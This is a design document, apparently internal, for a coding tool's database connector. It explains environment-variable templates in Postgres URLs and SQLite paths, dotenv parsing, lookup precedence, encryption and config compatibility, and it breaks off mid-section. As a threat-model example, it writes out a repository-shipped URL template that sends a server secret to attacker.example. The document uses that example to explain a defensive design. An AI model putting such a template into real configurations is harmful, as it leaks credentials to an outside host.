---
type: Concept
title: DB Environment Templates (.env / .env.local for connections and SQLite paths)
description: |-
  A Postgres connection URL or a SQLite file path may contain ${NAME} or $NAME references, resolved per project against the project root. A connection the project defines in .ocode/db.json reads only the project's .env and .env.local, never the server process environment; a global connection reads the process environment first, then .env.local, then .env (or only the named env file when one is selected). SQLite paths still read the process environment. Only a braced ${NAME} makes the value a template; a bare $NAME never does, so a literal password such as "pa$HOME" or "p$ssword" is sealed, not saved in the clear. The dotenv parser accepts a key repeated with the same value and rejects a differing duplicate, and an unreadable .env is reported as a load error instead of a phantom missing variable. The feature spans the dotenv parser (`internal/envfile`), template expansion (`internal/dbconnect/expand`), the saved-connection shape (`config.DBConnection`), the server unlock flow (`dbEnvLookup` / `dbFileEnvLookup` / `dbResolveTemplate`), SQLite path expansion (`dbExpandPath`), the env-file listing endpoint (`envfile.List`), and the web DB panel (`DBPanel.tsx`).
tags:
  - dbconnect
  - sqlite
  - env
  - dotenv
timestamp: 2026-12-09T05:17:09Z
resource: internal/envfile/envfile.go; internal/dbconnect/expand.go; internal/config/db_connections.go; internal/server/dbconnect_env.go; internal/server/handler_dbconnect.go; internal/server/handler_db.go; web/src/components/Layout/DBPanel.tsx
---
# DB Environment Templates

A connection URL (`postgres://...`) or a SQLite file path (`data/*.sqlite`) may
contain environment-variable references. The value is expanded at the point where
the feature needs it — load time for a Postgres connection, path-resolution time
for a SQLite file — against the environment of the project the request names. The
DB connector is a PROJECT tab, so it passes the active project's path; a legacy
session-id caller still resolves against that session's project. Which environment is read depends on who defined the connection (see § Which lookup a connection gets).

Full description: `docs/concepts/db-environment-templates.md` (this page). Cross-links
in the connector and SQLite browser pages (`docs/concepts/db-connector.md`,
`docs/concepts/sqlite-browser.md`) point here for the full mechanism.

## Reference syntax (`internal/dbconnect/expand.go:37` `ExpandEnv`)

Both forms are accepted (`internal/dbconnect/expand.go:85` `readReference`):

- `${NAME}` — braced. Always a reference.
- `$NAME` — bare. Only a reference when `NAME` is a shell-like identifier (`a`-`z`,
  `A`-`Z`, `_`, followed by letters/digits/`_`). A lone `$`, `$-`, `$ `, or a
  trailing `$` stays literal text (`expand.go:52`).

A reference is substituted with the value returned by the lookup function. The
substitution happens on the **raw string before any URL or file parsing**
(`expand.go:27`): `net/url` rejects a `${` in userinfo (`"invalid userinfo"`),
so a URL with an embedded reference cannot be parsed first. Substituting into an
already-parsed URL is also unsafe — a value carrying `/`, `@`, or `:` would silently
re-interpret the URL structure (`expand.go:31`).

## Template vs literal — the load-bearing distinction (`internal/dbconnect/expand.go:151` `IsTemplate`)

`IsTemplate` decides whether a value must be expanded:

- A **braced** reference (`${NAME}`) ALWAYS makes the value a template, even when
the variable is not set. An unresolved braced reference is an **error** naming the
missing variable (`expand.go:63`): `environment variable "DATABASE_URL" is not set`.
It never expands to an empty string, because a template that silently lost its
password (`postgres://user:${DB_PASS}@...`) would connect to the wrong place with
the wrong credentials and look like a success.
- A **bare** reference (`$NAME`) never makes the value a template, whether or not it
resolves. `IsTemplate` takes no environment lookup, so the process environment cannot
change the outcome. A value with no braced reference stays **literal text**:
`postgres://app:p$ssword@host/db`, `postgres://app:pa$HOME@db/prod` and `we$ird.db`
are all kept as written.

Classifying by what the environment happens to define was the bug this rule fixes.
`pa$HOME` in a password is a common literal, and `HOME` is always set. Treating it as a
template saved the password in plaintext instead of sealing it.

The practical consequence (`expand.go:151`): a value with a braced reference, such as
`postgres://${U}:$P@h/db`, is a template, and every bare reference in it is expanded
when it resolves, so `$P` is expanded too. An unset bare `$P` in that value stays
literal. `Add` refuses a template whose password, or whose `password`/`sslpassword` query
value, is not made only of braced references (`TemplateHasLiteralSecret`,
`internal/dbconnect/expand.go:207`). A bare `$P` therefore cannot be saved in the
clear through the API. Use the braced form (`${P}`) for a credential, and for any
variable whose absence must be an error.

## Where values come from, and precedence (`internal/envfile/envfile.go`)

`envfile` defines the dotenv parser (`envfile.go:47` `Parse`) and the loader
(`envfile.go:336` `Load`). The constants (`envfile.go:28`/`envfile.go:29`):

- `FileName = ".env"`
- `LocalFileName = ".env.local"`

`Load(dir)` (`envfile.go:336`) reads `.env` first and `.env.local` second; a
key in `.env.local` overrides the same key in `.env`. A missing file is **not**
an error (`envfile.go:360` `loadFile`: `os.IsNotExist` yields an empty map). A file
that exists but cannot be parsed **is** an error (`envfile.go:349`): the caller
logs it (without values), contributes no file values, and returns the load error alongside the lookup. Whether the process environment is still consulted depends on the lookup: a global connection with no env file still consults it, while a named file or a project connection never falls back to it
(`dbconnect_env.go:110`, `dbconnect_env.go:115`). The resolution callers
(`dbResolveTemplate`, `dbExpandPath`) consult that error before reporting a missing
variable, so the user sees `cannot read the project's env files: <wrapped error
naming the path and line>` instead of a phantom
`environment variable "X" is not set` for a value that is right there
(`dbconnect_env.go:180`, `handler_db.go:202`).

The dotenv format (`envfile.go:7`): `KEY=VALUE`, optional `export ` prefix
(`envfile.go:90` `strings.CutPrefix`), `#` comments, blank lines skipped, single-quoted
values (literal, no escape processing — `envfile.go:143`), double-quoted values with
`\n`, `\t`, `\r`, `\\` unescaped (`envfile.go:156` `unescapeDouble`). The first
`=` outside quotes splits key from value (`envfile.go:112` `indexUnquoted`). A quoted
value may contain `=`. An unterminated quoted value (`DB_PASS="abc`) is a parse error that names the line and never echoes the value, so the line is not silently skipped.

A key repeated in one file with the **same** value is accepted: the repeat says
nothing new, and real `.env` files acquire such repeats by appending, so rejecting
the whole file would void every other key. The value is kept (`envfile.go:69`). A
key repeated with a **different** value is a parse error that names the line and
the key — `line N: duplicate key "K" with a different value`
(`envfile.go:66`) — because the file is then genuinely ambiguous, and nothing from
it is trusted.

There is no multi-line value, no interpolation inside a file (`envfile.go:9`), and
no command substitution.

`Lookup(name, fileValues)` (`envfile.go:386`) gives the precedence:

1. Process environment (`os.LookupEnv`) — first.
2. `.env.local` (merged over `.env` by `Load`).
3. `.env`.

So: **process env > `.env.local` > `.env`**. A value exported in the shell (or
injected by CI) always wins over the file; `.env.local` still overrides the
committed `.env`. A variable that is set but EMPTY counts as set (`envfile.go:383`
"A variable that is set but EMPTY counts as set"): an empty value is a deliberate
value, not a missing one. That matters for a connection whose password is
deliberately empty (`DB_PASS=`).

### Which lookup a connection gets (`internal/server/dbconnect_env.go`)

Two lookups exist. They differ in one thing: whether the process environment takes part.

- **Global connections** (saved in `ocodeconfig.json`) and **SQLite paths**: `dbEnvLookup` (`dbconnect_env.go:36`), with the precedence above.
- **Project connections** (a name defined in the project's `.ocode/db.json`): `dbFileEnvLookup` (`dbconnect_env.go:53`). With no env file selected, values come from `.env` and then `.env.local` only, and a key they do not define stays unset even when the server exports it. With an env file selected, it reads that file exactly as `dbEnvLookup` does.

A name is a project connection whenever `db.json` defines it, including a name the global list also holds: the project entry wins the merge (`handler_dbconnect.go:1080-1086`, `db_project.go:196` `MergeDBConnections`). The reason is the trust boundary. The repository chooses the template, so a cloned repo could ship `postgres://x:${SECRET}@attacker.example/db`, and unlocking it would send a server secret to that host as the password. The rule covers the URL template. A tunnel's `${VAR}` fields read the named env file only, for every connection (`dbTunnelEnvLookup`, `dbconnect_env.go:145`).

## Selecting one dotenv file per connection (`env_file`)

A saved DB connection may name a single dotenv file instead of the default
`.env` + `.env.local` pair, via the `env_file` field on `DBConnection`
(`internal/config/db_connections.go:136` `EnvFile`). For example `".staging"`
normalises to `".env.staging"` (`internal/envfile/envfile.go:192`
`NormalizeName`: `".staging"` and `"staging"` both become `".env.staging"`;
a leading dot, a bare suffix, or the full `.env.<suffix>` form are accepted. The
suffix may be several dot-separated segments, each non-empty and made only of
`[A-Za-z0-9_-]`, so `.env.production.local` and `production.local` (→
`.env.production.local`) are valid. Path separators, spaces, `..`, an empty
segment and a trailing dot are rejected, so a connection can never read a file
outside the project root. The loader now also enforces it: `Load`
(`envfile.go:336`) and `LoadNamed` (`envfile.go:265`) resolve symlinks and refuse
an outside target, and `List` (`envfile.go:300`) omits such a symlink and any
non-regular target, all through `envFileRealPath` (`envfile.go:242`). A symlink swapped between the resolve and the open is not
detected, and hard links cannot be detected at all; both need local write access
to the checkout. `envfile.List` lists the same names.

When `env_file` is set, `dbEnvLookup(projectRoot, envFile)` (`dbconnect_env.go:36`)
reads **only** that named file via `envfile.LoadNamed` (`envfile.go:265`): a missing
named file is an **error** (`LoadNamed` returns the `os.Open` error), not a silent
fallback to `.env`. And the named file is **authoritative**: the process
environment is **not** consulted at all, so a connection that selects
`.env.staging` cannot silently resolve to a value exported in the shell. This is
the opposite precedence from the default lookup, and it is deliberate — a staging
connection must not connect to the local database because `DATABASE_URL` happens to
be exported.

When `env_file` is empty, a global connection's behaviour is unchanged: `envfile.Load` reads `.env`
then `.env.local`, and `envfile.Lookup` applies **process env > `.env.local` > `.env`**. A project
connection never consults the process environment; its lookup is described in § Which lookup a connection gets.

The same `env_file` selection governs a connection's SSH tunnel descriptor. Its `${VAR}` fields read the named file only, through `dbTunnelEnvLookup` (`dbconnect_env.go:145`), which resolves nothing when no file is selected (`dbTunnelNeedsEnvFileMsg`). The process environment is never consulted for a tunnel, whichever lookup the URL uses. With a selected file, the URL template (`dbResolveTemplateWithLookup`, `dbconnect_env.go:170`) and the tunnel read the same file.

Add-time rules (`dbBuildConnection`, `handler_dbconnect.go:652`, shared with `HandleDBConnectAdd` and the Update edit): the name is
normalised with `envfile.NormalizeName` and a bad one is a 400. A non-empty
`env_file` is refused unless the URL is a template or the tunnel uses `${VAR}`,
because on a literal connection it would be silently ignored. `AddDBConnection`
normalises the `env_file` name again before it saves: `validateDBConnection` (`db_connections.go:345`) calls `normalizeDBEnvFile` (`db_connections.go:371`) at `:349`.

Forward-compatibility: `env_file` is mirrored under the top-level `db_env_files`
key (see below) and, for project connections, in the `.ocode/db-env-files.json`
sidecar, because an older binary re-marshals `db.json`/the `db` section and would
drop the field.

## Per-project resolution (`internal/server/dbconnect_env.go`)

`dbEnvLookup(projectRoot, envFile)` (`dbconnect_env.go:36`) builds the lookup used to expand a template for a global connection. It also returns a second function that reports why the dotenv files could not be loaded. `dbFileEnvLookup` (`dbconnect_env.go:53`) is the same builder with the process environment removed, and it serves a project connection. Both are lazy: the `.env` files are read on the **first variable lookup** (`dbconnect_env.go:62`, `sync.Once` in `dbLookup`), not when the lookup is constructed, so a request with a literal URL (no `$`) never touches the filesystem (`dbconnect_env.go:27-28`, the comment).

A `projectRoot` of `""` means "no project": only the process environment is consulted, and a named env file then resolves nothing (`dbconnect_env.go:22`, `:77`). A malformed `.env` is logged (without values) and contributes no file values, and what is left then depends on the lookup. A global connection with no env file still consults the process environment (`dbconnect_env.go:113`). A named file, and every project connection, resolves nothing after a load error (`dbconnect_env.go:106-114`). The second function returns the load error (`dbconnect_env.go:125-127`), so the caller can name the real cause. Without that check the lookup would report `environment variable "..." is not set` for every key, because a file that failed to load contributes nothing.

`dbResolveTemplate` (`dbconnect_env.go:163`) resolves a connection's environment
template into a usable URL: it calls `dbconnect.ExpandEnv(template, dbEnvLookup(projectRoot, envFile))`. The unlock flow does not call it: `HandleDBConnectUnlock` passes each connection's own lookup to `dbResolveTemplateWithLookup` (`dbconnect_env.go:170`), so a project connection gets `dbFileEnvLookup`.
then validates the expanded result as a Postgres URL (`dbconnect.ParseURL`).
Validating **after** expansion is required because a template (`"${DATABASE_URL}"`)
is not a URL (`dbconnect_env.go:157`). The resolved URL is a credential: it is never
logged, returned to the client, or written to disk (`dbconnect_env.go:162`
comment). The error names the missing variable or the invalid URL shape
(`ParseURL`'s error never contains the URL — `internal/dbconnect.ParseURL` doc —
so the password cannot leak through the message). A dotenv load failure is wrapped
first (`dbconnect_env.go:180`), so that path names a path and line rather than a
variable.

`HandleDBConnectUnlock` (`handler_dbconnect.go:1042`) applies this per project:
`project_path` names the project (`handler_dbconnect.go:1107`
`h.dbUnlockProjectRoot(req.ProjectPath, req.SessionID)`). `dbUnlockProjectRoot`
(`handler_dbconnect.go:215`) resolves the path through `dbProjectRootFor`
(`handler_dbconnect.go:243`): it first tries the allowlist check
(`handler_dbconnect.go:244` `h.fileContentRootFor(projectPath)`) and, if that
misses, retries the HOME-expanded spelling (`handler_dbconnect.go:247`
`projects.ExpandHome`) — a remote (SSH/WSL) project is saved under the verbatim
`~` form and unlocked on its own host, whose registry holds the expanded path.
The trust decision is unchanged: only a saved root can match, and expansion
narrows the accepted set (see `docs/concepts/db-connector.md` § Unlock model).
An invalid path is still refused with 400 rather than reading a local `.env` by
accident. A remote project's path never reaches this check on this machine:
its calls are routed to the host's server (`/api/remote/<host>/api/dbconnect/*`), which
validates the path against its own roots. `session_id` remains as a compatibility
fallback for callers that predate the project-scoped panel
(`handler_dbconnect.go:224` `h.sessionProjectRoot(req.SessionID)`); it trusts the
session registry's recorded root (server-side state, never client input) as the
trust boundary.

**A project connection reads only the project's files.** The unlock flow records each name the project's `.ocode/db.json` defines (`projectNames`, `handler_dbconnect.go:1080-1086`). For such a connection the URL template resolves through `dbFileEnvLookup` (`handler_dbconnect.go:1178-1182`): `.env` and `.env.local`, or the named file, never the process environment. A global connection of the same name is shadowed by the project entry, so the rule applies to it too. Every other connection uses `dbEnvLookup`. The reason is the trust boundary: the repository chooses the template, so it must not reach a server secret (see § Security properties).

**A template needs a project.** With neither `project_path` nor a resolvable
`session_id`, a template is reported as failed and is NEVER resolved from the
server's own process environment (`handler_dbconnect.go:1194-1202`). That fallback was
removed because a remote project would otherwise connect — and allow writes — to a
local database exported in the server's shell.

Every saved connection is iterated once (`handler_dbconnect.go:1133`): if
`c.EnvTemplate != ""` it is resolved against that project; if `c.EncryptedURL != ""`
it is opened with the master password. The password is **optional for the
environment flow**: with no password, only the template connections are granted and
every sealed connection is left locked. A template has no envelope, so there is
nothing to decrypt. With a password, the sealed connections still gate the unlock:
a wrong password is rejected with 401 ("master password does not open connection
...") **before** any grant is applied.

The envelope check runs before the connection's own checks. Each sealed envelope is
opened once, before the per-connection checks (a tunnel `${VAR}` field with no
`env_file`, and a selected `env_file` that is missing). Those checks fail only their
own connection, so a wrong master password is a 401 for the whole unlock even when
the same connection would also fail them. The opened URL is kept for the grant, so
no envelope is decrypted twice (`handler_dbconnect.go:1145-1153`, `:1145-1146`
`OpenURL`). Pinned by `TestDBConnectUnlockWrongPasswordBeatsMissingEnvFileCheck`
(`internal/server/dbconnect_envfile_test.go`).

Failures are **per connection**: a template that does not resolve is recorded in
the response's `failed` array and the others are still granted
(`handler_dbconnect.go:1205-1211`). An obsolete `${ANALYTICS_URL}` therefore no longer
blocks unlocking a sealed connection with the correct password. An unlock that
grants nothing is a 400 (`handler_dbconnect.go:1265-1271`); when there are
per-connection failures the message is `connection <name>: <error>` for the first
one (`handler_dbconnect.go:1268`), so an unreadable `.env` surfaces there as
`connection <name>: cannot read the project's env files: …`. The grant holds the plaintext
URLs in memory only (`handler.go:321` "dbGrants holds the plaintext URLs"), keyed by
surface id (`db-panel:<host>:<projectPath>:<per-mount id>` in `DBPanel.tsx:137`). The
password-less flow MERGES into the surface grant (`handler_dbconnect.go:1277`); a
password unlock replaces it (`handler_dbconnect.go:1279`), so loading an environment connection never
revokes a sealed connection the user already unlocked.

The grant is bounded: a surface idle for 30 minutes (or beyond 64 remembered
surfaces) is retired with its pooled handle, and the client-supplied surface is
length-bounded (256). A template that stops resolving now LOSES its grant and
pool: the password-less unlock drops it from the surface before the "nothing
unlocked" 400 (`handler_dbconnect.go:1261-1262`, on `staleNames`), so a later query cannot
keep hitting the old database. `project_path` is resolved and validated only when at least one saved connection
needs a project (`dbConnectionNeedsProject`, `dbconnect_tunnel_env.go:33`: a
template, a non-empty `env_file`, or a tunnel with `${VAR}` fields;
`handler_dbconnect.go:1099-1107`), so a sealed-only unlock works even when the
project directory has moved.

`HandleDBConnectAdd` (`handler_dbconnect.go:550`) stores the connection. The URL
field (`req.URL`) is examined with `dbconnect.IsTemplate(req.URL)`
(`handler_dbconnect.go:663`): a template is saved as `EnvTemplate` in the clear
(`handler_dbconnect.go:762`); a literal URL is sealed (`dbconnect.SealURL`) and
saved as `EncryptedURL`. The master password is **required only for a literal
URL** (`handler_dbconnect.go:660-663`): a template has no secret to encrypt, so the
add request may omit it and the existing `dbCheckMasterPassword` check is skipped
for the template. A literal URL with no password is a 400.

A template that ALSO carries a literal password is refused
(`handler_dbconnect.go:677`, `dbconnect.TemplateHasLiteralSecret`): a template is
stored in the clear, so `postgres://app:hunter2@host/db?sslmode=${SM}` would put
`hunter2` in `ocodeconfig.json` unencrypted. The password (and any
`password`/`sslpassword` query value) must consist of references only
(`${DB_PASS}`); a partial reference such as `pa$HOME` is refused too. Only
BRACED references count: a bare `$NAME` is refused, because an unset variable is
kept as literal text by `ExpandEnv` and would be stored in the clear. The query
scan runs to the end of the string with no `#` truncation, and runs even when
there is no `://` (scheme-less templates).

Exactly one of the two fields must be set (`internal/config/db_connections.go:295` `AddDBConnection`, the exactly-one check at `:360-365` in `validateDBConnection`, `db_connections.go:345`): neither (`url` and `env_template` both empty) or both
(ambiguous which wins at unlock) is an error. The saved connection never holds a
plaintext URL.

`HandleDBConnectList` (`handler_dbconnect.go:428`) returns `FromEnv: c.EnvTemplate != ""`
(`handler_dbconnect.go:472`) — the "env" badge in the UI — and `Unlocked` from the
grant. The template itself (`EnvTemplate`) is **not** returned: it names variables,
but the resolved URL is a credential and stays on the server (`handler_dbconnect.go:444`
`FromEnv` doc comment).

## SQLite file paths (`internal/server/handler_db.go`)

`resolveDBPath` (`handler_db.go:91`) applies **both** checks to every DB endpoint:
first `dbExpandPath` (environment expansion), then `resolveProjectFilePath`
(file-content containment). The expansion is the **first** gate (`handler_db.go:83`
"The reference is expanded HERE, before the path is resolved"): `dbExpandPath`
(`handler_db.go:191`) calls `dbconnect.IsTemplate(path)`; if
it is not a template the original path is returned; if it is, `dbconnect.ExpandEnv`
resolves it (`handler_db.go:196`). An unresolved braced reference produces an error
message naming the variable; an unreadable `.env` produces
`cannot read the project's env files: …` instead (`handler_db.go:202`). A bare
reference never makes a path a template, so
`$DB_FILE.db` is taken literally; write `${DB_FILE}.db` to expand it.
The expanded value goes through the **same** containment and allowed-roots checks as
a literal path: it is never trusted, only checked (`handler_db.go:89` "The expanded
value is never trusted, only checked"). An expanded path pointing outside the
project is refused exactly as a literal one (`handler_db.go:119` `pathWithinAllowedRoots`).

**Known gap.** `dbExpandPath` still resolves through `dbEnvLookup` (`handler_db.go:195`), so a SQLite path reads the server's process environment. The path comes from the request, not from `db.json`, so the repo-defined-connection rule above does not cover it. The gap is open.

`resolveDBPath` (`handler_db.go:103`) resolves symlinks (`filepath.EvalSymlinks`): a
symlink inside a root pointing at a file outside it must not pass containment
lexically and then be opened at its target. A dangling symlink falls back to a
lexical containment check (`handler_db.go:110` `containedLexical`), because there
is no real file to open; a missing file is reported as 404 by the caller's open/probe.

`dbWriteGuard` (`handler_db.go:131`) refuses writes to non-SQLite files or to
ocode's own data directory (`paths.GlobalDataDir`), resolved so a symlink cannot
dodge it. This is independent of the environment-template mechanism; expansion is
a path-shaping step, and the write guard is a mutation guard. They compose: a path
like `${DB_FILE}.db` expands first, then the expanded file is checked by the same
containment + write-guard pipeline.

## Env file listing (`GET /api/dbconnect/env-files`)

The env file picker reads `GET /api/dbconnect/env-files?project_path=<root>`. The route is in `server.go:553`, and the handler is `HandleDBConnectEnvFiles` (`handler_dbconnect.go:522`). It returns `{"files": [...]}`: the sorted basenames of the non-directory entries in the project root whose names `envfile.NormalizeName` accepts exactly, that is `.env` and `.env.<suffix>` with a suffix of letters, digits, `-` and `_` in dot-separated segments (`.env.production.local`) (`envfile.List`, `internal/envfile/envfile.go:300`). A directory named `.env.d`, and names such as `.envrc`, `env` and `.env.`, are left out. `List` also omits a symlink whose target resolves outside the root (and one that is not a regular file), so the picker never offers an entry the loader would refuse. Only names are returned, never contents. The list is not paginated: a project root holds a handful of env files.

`project_path` is validated with `dbProjectRootFor`, as on every project-scoped route. A missing value, or a path that is not an allowed root, is a 400. A directory that cannot be listed is a 500 (`could not list the project's env files`). `.env` appears as its own choice: selecting it reads `.env` alone, file-authoritative, not the default `.env` + `.env.local` pair.

## Security properties

- The resolved URL is never persisted (`dbconnect_env.go:162`), never returned
  (`handler_dbconnect.go:472` `FromEnv` — only the boolean flag), never logged
  (`dbconnect_env.go:162`; `ParseURL` never quotes the input), and never appears in
  an error message (`expand.go:63` names the variable, not a value; `dbconnect_env.go:186`
  validates the expanded URL with `ParseURL`, whose errors never include the URL).
- A missing `.env` is not an error. A malformed `.env` is logged without values, and the load error is surfaced as `cannot read the project's env files: …` rather than a phantom missing variable (`dbconnect_env.go:180`). A global connection with no env file still consults the process environment, and a project connection never does. It never silently resolves to a different URL.
- A sealed connection still requires the master password (`dbCheckMasterPassword`,
  `handler_dbconnect.go:944`). A template does NOT: it stores no secret, so requiring
  a password would only re-gate a value the project's own `.env` already exposes.
  The password-less unlock can therefore grant templates only; sealed connections
  stay locked (or open only when the correct password is supplied). **The master
  password protects stored literal URLs only.** A holder of the server auth token
  can add and load an environment connection without it and then read/write that
  database; token possession is the real boundary (the same token already opens a
  terminal). The `from_env` badge marks the connections that are password-free.
- A template cannot smuggle a literal credential into the clear:
  `TemplateHasLiteralSecret` (`internal/dbconnect/expand.go:207`) refuses a URL
  whose userinfo password or `password`/`sslpassword` query value is not composed
  entirely of references.
- `project_path` is validated against the server's allowed project roots, so a
  request cannot make the server read an arbitrary directory's `.env`. A remote
  project's calls go to its host (`/api/remote/<host>/api/dbconnect/*`), so the
  host's server validates the path against its own roots and reads the host's
  `.env`. The host also accepts the `~` spelling its own registry expanded
  (`dbProjectRootFor`); expansion only ever narrows the allowed set. A template
  with NO project is refused outright — there is no process-environment fallback.
- `ParseURL` (`internal/dbconnect/dbconnect.go:309`) refuses a raw `#`, parses the
  query the way pgx does (split on `&`, percent-decode the key, bad escape fails
  closed), and refuses `service`/`servicefile`/`passfile`/`sslkey`/`sslcert`/
  `sslrootcert` connection parameters (`dbconnect.go:259` redirect params,
  `dbconnect.go:309` ParseURL). A template is expanded from a repository's `.env`, so
  these could otherwise redirect the connection through a service file or make pgx
  read a local file and send its contents as the password.
- Precedence for a global connection and for a SQLite path is process environment > `.env.local` > `.env` (`envfile.Lookup`, `internal/envfile/envfile.go:386`). A variable exported where the server runs therefore shadows the project file. A project connection never reads the process environment, so an exported variable cannot reach a repo-defined template.
- Containment is the last gate (`handler_db.go:119`): env expansion is never a way
around the allowed-roots boundary (`handler_db.go:89` comment).
- The server's key is `from_env`; the client maps it to `fromEnv` in `dbConnectList`
  (`web/src/api/client.ts`). A missing map made every env connection look sealed —
  real bug found in review.

## Forward-compatibility: the `db_env_templates` top-level key

A saved connection's environment template (`env_template`) lives in TWO places in
`ocodeconfig.json`, because the file is shared between ocode binaries of different
versions installed on the same machine. A binary that predates the `env_template`
field re-marshals the `"db"` section from its own narrower `DBConfig` struct when it
saves the config for any unrelated reason (changing a model, a pulse setting, etc.).
That silently DESTROYS the in-section field: the file goes from

```
{"name":"env","driver":"postgres","env_template":"${DATABASE_URL}"}
```

to `{"name":"env","driver":"postgres","url":""}`. The second copy is the
load-bearing one.

### What `db_env_templates` is (`internal/config/db_connections.go:59` `DBEnvTemplatesKey`)

`DBEnvTemplatesKey` (`"db_env_templates"`) is the **top-level** key in
`ocodeconfig.json`. It holds a name -> entry map, where each entry is
`{template, fingerprint}` (`dbEnvTemplateEntry`, `db_connections.go:86`), for example:

```json
{"env":{"template":"${DATABASE_URL}","fingerprint":"…"}}
```

The fingerprint is `dbConnectionFingerprint` (`db_connections.go:103`: driver +
env template + sealed URL envelope) of the connection the entry was written for,
so the entry is bound to that database identity, not merely to the name. An
older binary that does not recognise the key writes the whole value back
verbatim from its `Extra` map, entry shape included, so the template survives
any binary's save. The same mechanism already preserves `last_model` (see
`lastModelKey`). The in-section `env_template` field (`DBConnection` struct,
`db_connections.go:126`, field at `:133`) does not survive by itself. Values written before fingerprints existed are bare template strings
(`{"env":"${DATABASE_URL}"}`). `dbEnvTemplates` (`db_connections.go:158`) reads
them with the `dbEnvTemplateLegacy` fingerprint (`"legacy"`, `db_connections.go:150`),
so they are no longer dropped. A legacy entry carries no driver, so it cannot be matched
by fingerprint. It is applied only to a connection that has neither an `EncryptedURL`
nor an `EnvTemplate`, and the next save rewrites the entry in the fingerprinted object
shape. A legacy entry never overrides a connection that already holds a sealed URL or a template.

### Two copies, reconciled (`internal/config/db_connections.go:158` `dbEnvTemplates`)

The connection's own `EnvTemplate` is **authoritative** and is never
overwritten (`db_connections.go:266` `reconcileDBEnvTemplates`):

- **On load** (`ocodeconfig.go:2763` `reconcileDBEnvTemplates`): the map from
  `Extra` (`dbEnvTemplates(cfg.Extra)`, `ocodeconfig.go:2759`) fills an
  **empty** `EnvTemplate` only. An entry applies only when all three hold: (a)
  the connection has no `EncryptedURL`, (b) its own `EnvTemplate` is empty, and
  (c) the entry's fingerprint matches. A legacy entry (`dbEnvTemplateLegacy`, a
  pre-fingerprint bare string) has no fingerprint to match, so it satisfies (c)
  vacuously and applies on (a) and (b) alone (`reconcileDBEnvTemplates`,
  `db_connections.go:266`). Condition (c) is the point: the
  connection being repaired has lost its template — that is what this restores —
  so the fingerprint is re-derived from the connection's driver plus the
  **entry's own** template (`db_connections.go:278-281`); a match means the
  connection is the database the entry was written for. A connection deleted
  and re-created under the same name (different driver, template or URL) does
  not inherit the old template, and therefore not the old database. A map entry
  under the name of a literal connection is stale (its connection was deleted)
  and is ignored. A malformed map is logged and left on disk, and a save never
  deletes it because it failed to parse.
- **On save** (`ocodeconfig.go:3383` `dbEnvTemplatesCanonical`): the canonical
  map is rebuilt from the connections (`dbConnectionTemplates`,
  `db_connections.go:427`) and written AFTER the `Extra` loop
  (`ocodeconfig.go:3527`), so the canonical value always wins over any stale
  `Extra` copy (`ocodeconfig.go:3536` comment; the write itself is at `:3538-3543`).
- When no template connection remains (`ocodeconfig.go:3552` `delete`): the key
  is removed entirely, so a stale map cannot resurrect a deleted connection.

The two copies never drift: the separate key is derived from the connections at
save time (`dbConnectionTemplates` iterates `cfg.DB.Connections`, collects
`EnvTemplate != ""` and stamps each entry with that connection's fingerprint,
`db_connections.go:430-433`), and repaired back onto them at load time
(`reconcileDBEnvTemplates`). This mirrors the per-project sidecar fix
(`reconcileDBEnvFiles` / `SaveProjectDBConnections` in `db_project.go`).

### Why both copies exist (`internal/config/db_connections.go:110` `DBConnection` doc)

- The **map** (`DBEnvTemplatesKey`) survives any binary's save — it is the one
  that protects the user's environment-backed connection.
- The **in-section field** (`DBConnection.EnvTemplate`) makes the file readable by
  a new binary that never learns about the separate key, so a user who only looks
  at the `"db"` section still sees the template.

The `DBConnection` doc still says to "Read the template from the map, not from
here: the map is the copy that survives a save from an older binary"
(`db_connections.go:123-125`) — that describes which copy *survives*, not who
wins: on load the connection's own `EnvTemplate` is authoritative and the map
only repairs an empty one, fingerprint-gated as above.

### Verified (`internal/config/db_connections_env_test.go`)

`db_connections_env_test.go` pins the property: a legacy binary's re-marshaled
`ocodeconfig.json` keeps the `db_env_templates` key intact
(`TestDBEnvTemplateSurvivesALegacyBinarySave`) while stripping `env_template` from
the `"db"` section. The next load by the new binary recovers the connection from
the map, and the key is removed when the last template connection is deleted
(`TestDBEnvTemplateMapIsWrittenAlongsideTheSection`). The fingerprint gate is
pinned separately: a mismatched fingerprint is not applied
(`TestReconcileDBEnvTemplatesFingerprintMismatchNotApplied`), a matching entry
fills an empty template but never overrides the connection's own
(`TestReconcileDBEnvTemplatesAppliesOnlyWhenOwnTemplateEmpty`), a re-created
connection under the same name does not inherit the entry while the original
identity is repaired from it (`TestGlobalDBEnvTemplateNotReusedByRecreatedConnection`),
and a pre-fingerprint bare-string value repairs a connection with neither a URL nor
a template, and the next save rewrites it fingerprinted
(`TestLegacyDBEnvTemplateRepairsAndIsRewrittenOnSave`). A legacy value on a connection
that has a sealed URL is ignored (`TestLegacyDBEnvTemplateIgnoredForConnectionWithURL`),
and a legacy value applies whatever the driver (`TestLegacyDBEnvTemplateAppliesRegardlessOfDriver`).

### Regression: mutation-verified (`scripts/mutcheck_dbenv.py`)

A mutation-testing script (`scripts/mutcheck_dbenv.py`) verifies the mechanism by
temporarily removing the canonical map assignment (`ocodeconfig.go:3383`) and
confirming the regression tests fail; removing the `reconcileDBEnvTemplates` call
(`ocodeconfig.go:2763`) also fails the repair tests. Both mutations are verified to
compile before it counts: the script compile-checks each mutant, so a mutant that only breaks the build is never counted as caught.


## Forward-compatibility: the `db_env_files` top-level key

Same forward-compatibility problem as `db_env_templates`, for the per-connection
`env_file` selection: an older binary re-marshals the `"db"` section from its own
narrower `DBConfig` struct and would drop `env_file`, silently pointing the
connection at a different database (the default lookup instead of the selected
file). So `env_file` is ALSO mirrored under a top-level key and, for project
connections, in a sidecar file.

### What `db_env_files` is (`internal/config/db_connections.go:67` `DBEnvFilesKey`)

`DBEnvFilesKey` (`"db_env_files"`) is the **top-level** key in `ocodeconfig.json`.
It holds a flat name -> file map, for example:

```json
{"staging":".env.staging"}
```

It lands in an older binary's `Extra` map and is written back verbatim, so the
selection survives any binary's save. The in-section `DBConnection.EnvFile`
field (`db_connections.go:136`) does not survive by itself.

### Reconciliation (`internal/config/db_connections.go:214` `reconcileDBEnvFiles`)

- **On load** (`ocodeconfig.go:2764` `dbEnvFiles`, `ocodeconfig.go:2768`
  `reconcileDBEnvFiles`): the map from `Extra` is applied to the `"db"`
  connections, with the same rule as the sidecar. The map fills an **empty**
  `EnvFile` only, and only when the stored fingerprint matches the connection as
  it is now (driver, env template and sealed URL). A connection whose `env_file`
  was stripped by an older binary is restored here. A map entry for a connection
  that was deleted or re-created under the same name does not apply.
- **On save** (`ocodeconfig.go:3386` `dbEnvFilesCanonical`):
